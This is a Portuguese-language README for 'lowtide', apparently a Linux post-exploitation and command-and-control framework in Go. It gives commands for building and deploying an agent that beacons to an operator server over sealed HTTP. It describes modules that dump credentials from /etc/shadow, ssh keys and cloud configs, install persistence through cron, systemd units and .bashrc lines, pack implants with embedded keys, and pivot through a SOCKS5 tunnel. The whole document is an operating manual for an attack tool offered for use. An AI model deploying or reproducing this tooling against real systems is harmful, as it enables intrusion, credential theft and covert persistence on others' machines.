<div align="center">
  <img src="assets/banner-dark.svg" alt="lowtide" width="100%">
</div>

<br>

O **lowtide** é um framework enxuto de pós-exploração para Linux. Um único binário Go é servidor, agente e console do operador ao mesmo tempo: beacon em HTTP long-poll selado, módulos de tarefa, transferência de arquivos, persistência, recon, coleta de credenciais e pivô SOCKS5. Sem bibliotecas de terceiros, sem dependências em tempo de execução.

[English](README.md)

---

## Início rápido

```bash
# 1. compilar
go build -o lowtide .
# ou: make build

# 2. chave mestra (mantenha em segredo, nunca faça commit)
./lowtide genkey --out lowtide.key

# 3. servidor
./lowtide server --listen 127.0.0.1:8433 --key lowtide.key --audit audit.jsonl

# 4. agente no alvo (copie o binário e o arquivo de chave)
./lowtide agent --server http://10.0.0.5:8433 --key lowtide.key

# 5. console do operador
./lowtide op --server http://127.0.0.1:8433 --key lowtide.key
```

```
lowtide> agents
  # ID                 HOST                 USER     OS/ARCH       LAST      STATE  Q
 1  web01-4f2a         web01                www-data linux/amd64   2s        online 0

lowtide> use 1
selected web01-4f2a (web01 www-data@linux/amd64)

lowtide[web01]> run id; uname -sr
uid=1000(www-data) gid=1000(www-data) groups=1000(www-data)
Linux 6.12.121-amd64
```

---

## Arquitetura

```
                      ┌─────────────────────────────────────────────┐
                      │              lowtide server                 │
  operator console ──►│  /v1/op/*    agents registry, task queue,   │
  (sealed, optional   │              result waiters, tunnel mux     │
   bearer token)      │  /v1/agent/* beacon long-poll, tunnel I/O   │
                      └───────────────────┬─────────────────────────┘
                                          │ HTTP(S), AES-256-GCM sealed bodies
                        ┌─────────────────┴──────────────────┐
                        ▼                                    ▼
                 agent A (beacon/20s)                 agent B (beacon/20s)
                 tasks in goroutines                  files, recon, persist
                 tunnel broker ◄──► socks5 proxy      tunnel broker
```

| Componente | Papel | Fala com |
|-----------|-------|----------|
| `lowtide server` | registro de agentes, fila de tarefas, espera de resultados, multiplexador de túneis, auditoria JSONL | agentes e operador |
| `lowtide agent` | ciclo long-poll, despacho de tarefas, módulos, broker de túnel | só o servidor (saída) |
| `lowtide op` | REPL, cliente da API selada, listener SOCKS5 local | só o servidor |
| `lowtide pack` | compila um agente com URL do servidor e chave embutidas | — |
| `lowtide genkey` | grava chave mestra de 32 bytes (hex, modo 0600) | — |

O agente nunca escuta. Mantém uma requisição HTTP de saída aberta (`POST /v1/agent/beacon`, 20 s por padrão); o servidor responde no instante em que uma tarefa entra na fila, então a latência de comando é um round-trip, não um intervalo de beacon. Resultados das tarefas concluídas viajam na requisição seguinte. Túneis usam o mesmo canal HTTP selado com dois endpoints long-poll.

---

## Comandos do console

| Comando | Efeito |
|---------|--------|
| `agents` | lista agentes registrados, último contato, estado, tarefas na fila |
| `use <id\|#n>` | seleciona agente por prefixo de id ou índice da lista |
| `info` | detalhes do agente selecionado |
| `run <cmd>` | `/bin/sh -c` no agente (60 s padrão, saída limitada a 1 MiB por stream) |
| `sysinfo` | kernel, os-release, memória, uptime, interfaces, rota padrão, sockets em escuta |
| `ps [filtro]` | lista de processos via `/proc`, filtro de substring opcional |
| `ls <path>` | listagem estilo ls com mtime e destino de symlinks |
| `cat <path>` | arquivo texto; binário é sinalizado e vai em base64 nos dados |
| `get <remoto> [local]` | download com verificação sha256 (limite 32 MiB) |
| `put <local> <remoto>` | upload atômico via arquivo temporário + rename (`--mode 0755`) |
| `rm [-r] <path>` | remove arquivo ou árvore |
| `recon` | uid, sudo, SUID/SGID, file caps, cron, caminhos graváveis, ssh, segredos de env |
| `creds` | segredos de env, `/etc/shadow`, chaves ssh, configs cloud, netrc, git/docker/kube, históricos |
| `persist <install\|remove\|status>` | `--method cron\|systemd\|bashrc --name NOME` |
| `socks <porta> \| socks stop` | proxy SOCKS5 local em 127.0.0.1 pelo agente selecionado |
| `sleep <dur>` | altera o tempo de espera do long-poll do agente |
| `kill` | agente sai depois de enviar o resultado final |
| `exit` | sai do console |

---

## Módulos de tarefa

| Tipo | Args | Retorno |
|------|------|---------|
| `exec` | `cmd`, `timeout` | stdout, stderr, código de saída em `data.exit` |
| `sysinfo` | — | resumo do sistema formatado |
| `ps` | — | tabela de processos |
| `ls` | `path` | listagem + entradas estruturadas |
| `cat` | `path`, `max` (2 MiB padrão) | texto ou base64 |
| `get` | `path`, `max` (limite 32 MiB) | base64 + tamanho + sha256 |
| `put` | `path`, `data` (base64), `mode`, `name` | bytes gravados + sha256 |
| `rm` | `path`, `recursive` | — |
| `recon` | — | relatório textual de triagem |
| `creds` | — | dump textual (limite 256 KiB de saída, 8 KiB por arquivo) |
| `persist` | `op` (`install`/`remove`/`status`), `method`, `name` | linhas de status dos artefatos |
| `sleep` | `duration` | novo valor de espera |
| `kill` | — | encerra o agente |
| `tunnel_open` | interno (`tunnel_id`, `host`, `port`) | disca o alvo e inicia o broker |

Limites embutidos nos módulos: exec trunca cada stream em 1 MiB, `get`/`put` carregam no máximo 32 MiB por tarefa, `creds` para em 256 KiB no total, a varredura SUID/capabilities percorre `/bin /sbin /usr/bin /usr/sbin /usr/local/{bin,sbin} /opt /snap/bin` até três níveis.

---

## Protocolo

Todo corpo HTTP é um envelope JSON:

```json
{ "v": "0.1.0", "n": "<nonce de 12 bytes em base64>", "d": "<cifra+tag em base64>" }
```

- Cifra: AES-256-GCM.
- Chaves: três chaves direcionais por chave mestra, derivadas com HMAC-SHA256 e usadas como `lowtide/a2s` (agente → servidor), `lowtide/s2a` (servidor → agente), `lowtide/op` (operador → servidor). O rótulo também é o additional data do GCM, então uma cifra selada para uma direção não abre na outra.
- Nonces: aleatórios por mensagem.
- Chave mestra: 32 bytes aleatórios em 64 caracteres hex (linhas vazias e comentários são ignorados).

| Endpoint | Método | Corpo selado | Long-poll |
|----------|--------|--------------|-----------|
| `/healthz` | GET | — | não |
| `/v1/agent/beacon` | POST | beacon + resultados → tarefas | até `wait` (20 s) |
| `/v1/agent/tunnel/up` | POST | frame de túnel → ack | não |
| `/v1/agent/tunnel/down` | POST | poll de túnel → frame | até `wait` (20 s) |
| `/v1/op/agents` | POST | resumos de agentes | não |
| `/v1/op/task` | POST | enfileira tarefa → id | não |
| `/v1/op/result` | POST | espera resultado | até `wait` (60 s) |
| `/v1/op/tunnel/open` | POST | cria túnel, enfileira dial | não |
| `/v1/op/tunnel/send` | POST | frame para o agente | não |
| `/v1/op/tunnel/recv` | POST | frame do agente | até `wait` (25 s) |
| `/v1/op/tunnel/close` | POST | encerra túnel | não |

Endpoints de operador aceitam `Authorization: Bearer <token>` quando o servidor roda com `--token` (ou `LOWTIDE_TOKEN`). Agentes autenticam apenas pelo corpo selado. TLS disponível com `--tls-cert` / `--tls-key` no servidor e `--insecure` no agente e no operador para certificados autoassinados.

A auditoria (`--audit arquivo.jsonl`) anexa um objeto JSON por evento: `agent_new`, `task`, `result`, `tunnel_open`, `auth_fail`.

---

## Persistência

`persist install --method <m> --name <n>` copia o binário do agente em execução para `/usr/lib/<n>/<n>` (root) ou `~/.local/share/<n>/<n>` (usuário), grava a chave ao lado como `<n>.key` (0600) e registra um lançador:

| Método | Root | Usuário sem privilégio |
|--------|------|------------------------|
| `cron` | `/etc/cron.d/<n>` com `@reboot root ...` | linha `@reboot ... #lt:<n>` via `crontab -` |
| `systemd` | `/etc/systemd/system/<n>.service`, `systemctl enable --now` | `~/.config/systemd/user/<n>.service`, `systemctl --user enable --now` |
| `bashrc` | linha em `~/.bashrc`: `( setsid ... & ) #lt:<n>` | igual |

Todo artefato leva o marcador `#lt:<nome>`; `persist remove` apaga a unidade/arquivo cron ou retira as linhas marcadas, para/desabilita a unidade e remove binário e chave copiados. `persist status` informa quais peças existem.

---

## Pivô (SOCKS5)

```
curl --socks5-hostname 127.0.0.1:1080 http://10.10.0.20:8080/secret
        │
        ▼
 operador: 127.0.0.1:1080 SOCKS5 ── POST /v1/op/tunnel/{open,send,recv} ──► servidor
                                                                               │ tarefa tunnel_open
                                                                               ▼
                                                        agente disca 10.10.0.20:8080
                                                        chunks via /v1/agent/tunnel/{up,down}
```

`socks <porta>` inicia um listener local preso a 127.0.0.1, aceita SOCKS5 CONNECT (sem auth, IPv4/domínio/IPv6), abre um túnel no servidor para o host:porta pedido e bombeia chunks de 32 KiB nos dois sentidos. `socks stop` fecha todos os proxies da sessão, e sair do console também. Existe um túnel por conexão SOCKS5.

---

## Implantes empacotados

```bash
./lowtide pack --server https://10.0.0.5:8433 --key lowtide.key -o agent.bin
```

O `pack` recompila o binário com `main.embedServer` e `main.embedKey` via `-ldflags`. O arquivo resultante inicia um agente quando executado sem argumentos; flags continuam sobrepondo os valores embutidos. A chave fica embutida no binário, então trate esse binário como credencial.

---

## Modelo de segurança

- Confidencialidade e integridade de toda requisição e resposta dependem da chave pré-compartilhada de 32 bytes. Quem tem a chave fala o protocolo; não há credencial por agente.
- Proteção extra da API de operador: bind em 127.0.0.1 (padrão), `--token` para checagem bearer e TLS opcional. A comparação do token é constant-time.
- Sem forward secrecy. Sem rotação de chave. Trocar a chave exige recompilar/re-empacotar e reiniciar.
- O estado do servidor (agentes, tarefas pendentes, resultados, túneis) vive em memória. Após reiniciar, agentes se registram de novo no próximo beacon; tarefas e resultados em voo se perdem.
- Replay de envelopes capturados não é impedido; o GCM autentica conteúdo e direção, não frescor.
- Resultados ficam em memória até serem coletados por um waiter (ou descartados quando o waiter expira). Assume-se um operador por vez.

---

## Limites

- **Só Linux.** Os módulos leem `/proc`, usam `syscall.Getxattr`, `syscall.Uname` e caminhos POSIX.
- **Sem TTY interativo.** `run` é um `/bin/sh -c` sem estado por tarefa; não há sessão PTY, job control nem streaming de saída. A saída chega quando o comando termina ou o timeout expira.
- **Cadência do long-poll.** A latência de `run` é um round-trip enquanto o beacon está aberto. Uma tarefa `sleep` aumenta o tempo de espera; espera curta significa mais requisições.
- **Transferências são arquivo inteiro por tarefa**, limitadas a 32 MiB nos dois sentidos. Sem retomada em chunks.
- **`recon`, `creds`, `sysinfo` são parsers textuais de melhor esforço** de `/proc`, `/etc` e homes; arquivos ilegíveis são informados, não forçados.
- **Ativação do `systemd`** depende de systemd ativo no alvo; se `systemctl enable --now` falhar, o arquivo da unidade fica no lugar e o erro aparece. O binário copiado e a chave ficam visíveis no disco.
- **SOCKS5 só suporta CONNECT** (sem BIND, sem UDP associate, sem autenticação). Cada chunk é uma requisição HTTP, então transferência em volume fica limitada por requisição.
- **O `pack` exige Go na máquina de build** e embute a chave no artefato.

---

## Estrutura do repositório

```
main.go                    CLI: genkey, server, agent, op, pack
internal/proto/proto.go    selagem do envelope, chaves direcionais, tipos
internal/server/server.go  handlers HTTP, registro de agentes, fila, túneis, auditoria
internal/agent/agent.go    ciclo de beacon, despacho de tarefas
internal/agent/exec.go     execução de shell com buffers limitados
internal/agent/files.go    ls, cat, get, put, rm
internal/agent/sysinfo.go  uname, os-release, memória, interfaces, sockets, ps
internal/agent/recon.go    triagem de privilégio e exposição, coleta de credenciais
internal/agent/persist.go  lançadores cron, systemd, bashrc
internal/agent/tunnel.go   goroutines do broker de túnel
internal/op/op.go          cliente da API selada do operador
internal/op/repl.go        console do operador
internal/op/socks.go       listener SOCKS5 local
assets/banner-dark.svg     cabeçalho do README
```

Compile com `make build` (host) ou `make cross` (estático linux/amd64 + linux/arm64 em `dist/`). Requer Go 1.22+. `make vet` roda `go vet ./...`.

---

## Licença

MIT
